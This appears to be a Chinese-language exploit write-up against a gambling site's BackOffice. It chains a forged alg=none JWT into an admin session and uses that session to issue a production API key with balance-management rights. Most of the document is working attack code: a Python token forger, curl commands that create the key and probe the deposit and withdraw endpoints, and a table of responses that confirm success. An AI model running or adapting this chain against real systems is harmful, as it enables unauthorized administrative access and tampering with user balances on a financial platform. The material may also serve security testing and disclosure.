# games.<brand>.com BackOffice 越权签发带余额管理权限的生产 API Key

## 漏洞链

1. `/game-launch/{provider}/{slug}?token=<JWT>` 不校验 JWT 签名（接受 `alg=none`、任意签名）→ 用 `sub=1` 冒充管理员，换到已认证 `laravel_session`。
2. 该会话可进 `/backend`（Dashboard）。
3. `/backend/api/create` 无二次校验、无权限分级：任何进入后台的会话都能签发任意权限位的 API Key，包括 `api_type=full` + `can_manage_balance=1`。
4. 新建的 Key 立即对 `/api/v1/balance/deposit`、`/api/v1/balance/withdraw` 生效；不带该权限位的既有生产 Key 一律 403。

## 完整复现

### 0) 基线
```bash
curl -sk -o /dev/null -D - "https://<HOST>/backend" | head -5
# 期望 302/307 -> /login（后台受保护）
```

### 1) 伪造 alg=none JWT 并换 laravel_session
```bash
TOKEN=$(python3 - <<'PY'
import base64, json, time
def b(o):
    return base64.urlsafe_b64encode(json.dumps(o, separators=(',', ':')).encode()).rstrip(b'=').decode()
print(b({"typ": "JWT", "alg": "none"}) + "." +
      b({"sub": "1", "iat": int(time.time()), "exp": int(time.time()) + 3600}) + ".")
PY
)

curl -sk -c jar.txt -o /dev/null -D - \
  "https://<HOST>/game-launch/PragmaticLive/GameShowsLobby?token=$TOKEN" | head -10
# 判据：HTTP 302 Location: /game/PragmaticLive/GameShowsLobby
#       Set-Cookie: laravel_session=...
```

### 2) 确认后台 + 取 CSRF
```bash
curl -sk -b jar.txt "https://<HOST>/backend" | grep -o '<title>[^<]*'
# 判据：Dashboard - <BRAND>

curl -sk -b jar.txt -c jar.txt "https://<HOST>/backend/api/create" \
  | grep -o 'name="_token" value="[^"]*"'
```

### 3) 新建 Full Access + 余额管理权限的 API Key
```bash
curl -sk -b jar.txt -D - -o /dev/null -X POST "https://<HOST>/backend/api/create" \
  -F "_token=<CSRF>" \
  -F "name=<任意名>" \
  -F "keygen=ek_<32+ 位随机 hex>" \
  -F "can_read_games=1" \
  -F "can_launch_games=1" \
  -F "can_manage_balance=1" \
  -F "can_view_stats=1" \
  -F "api_type=full" \
  -F "shop_id=<有效 shop id>" \
  -F "status=1"
```
判据：`HTTP 302 Location: https://<HOST>/backend/api`，列表新增一行 `Active  Full Access`。

要点：
- `keygen` 必须是 `ek_` 前缀形态，其余为随机 hex；后台不校验强度、不回显遮罩。
- `api_type=full` 与 `can_manage_balance=1` 是解���余额写端点的关键位。
- `shop_id` 必须是该后台存在的 shop，否则列表按 shop 过滤后看不到。

### 4) 回读权限位
```bash
curl -sk -b jar.txt "https://<HOST>/backend/api/<新id>/edit" \
  | grep -o 'name="can_manage_balance"[^>]*'
# 判据：name="can_manage_balance" value="1" checked
# 同时该页明文回显 keygen（说明 Key 可完整取回）
```

### 5) 差分验证余额写端点已解锁
```bash
# 新 Key
curl -sk -X POST "https://<HOST>/api/v1/balance/withdraw" \
  -H "X-API-Key: ek_<新key>" -H 'Content-Type: application/json' \
  -d '{"user_token":"<探针user_token>","amount":"1.00","transaction_id":"probe-w-1"}'
# -> 400 {"success":false,"error":{"code":400,"message":"Insufficient balance"}}
#    = 权限层已通过，卡在余额校验

# 对照：不带 can_manage_balance 的既有 Key
# -> 403 {"message":"API key does not have permission to manage balance"}

# deposit 空体
curl -sk -X POST "https://<HOST>/api/v1/balance/deposit" \
  -H "X-API-Key: ek_<新key>" -H 'Content-Type: application/json' -d '{}'
# -> 422 参数校验（同样证明权限层放行）
```

## 判定表

| 响应 | 含义 |
|---|---|
| 302 → /backend/api 且列表出现新行 | Key 创建成功 |
| edit 页 `can_manage_balance value="1" checked` | 权限位已写入 |
| 400 `Insufficient balance` | 权限已通过，余额不足（预期） |
| 422 参数校验 | 权限已通过，参数缺失（预期） |
| 403 `does not have permission to manage balance` | 该 Key 无权限位（对照组） |
| 302 → /login | laravel_session 失效，回第 1 步 |

## 边界与失败原因

- **不是外部代付通道**：`/api/v1/balance/withdraw` 是对平台内部账本的按 `user_token` 扣减，需该 `user_token` 自身有足够余额；请求不含收款地址、银行卡、网关、通道参数。
- **命名空间隔离**：`user_token` 空间与 BackOffice 玩家（数字 id）不是同一套，不能据此扣减平台真实玩家余额。
- 只读探针可用 `GET /api/v1/users/<user_token>`、`GET /api/v1/balance/<user_token>` 确认 Key 生效与余额。
- 失败常见原因：keygen 格式不合格；shop_id 无效；仍用旧 Key 打余额端点；会话过期。

## 结论

拿到了「可对 API 用户余额做内部账本加/扣款」的生产商户凭证（权限面提升），但未打通到外部资金落地；本目标上该链路的终点是内部账本，不是真实出款通道。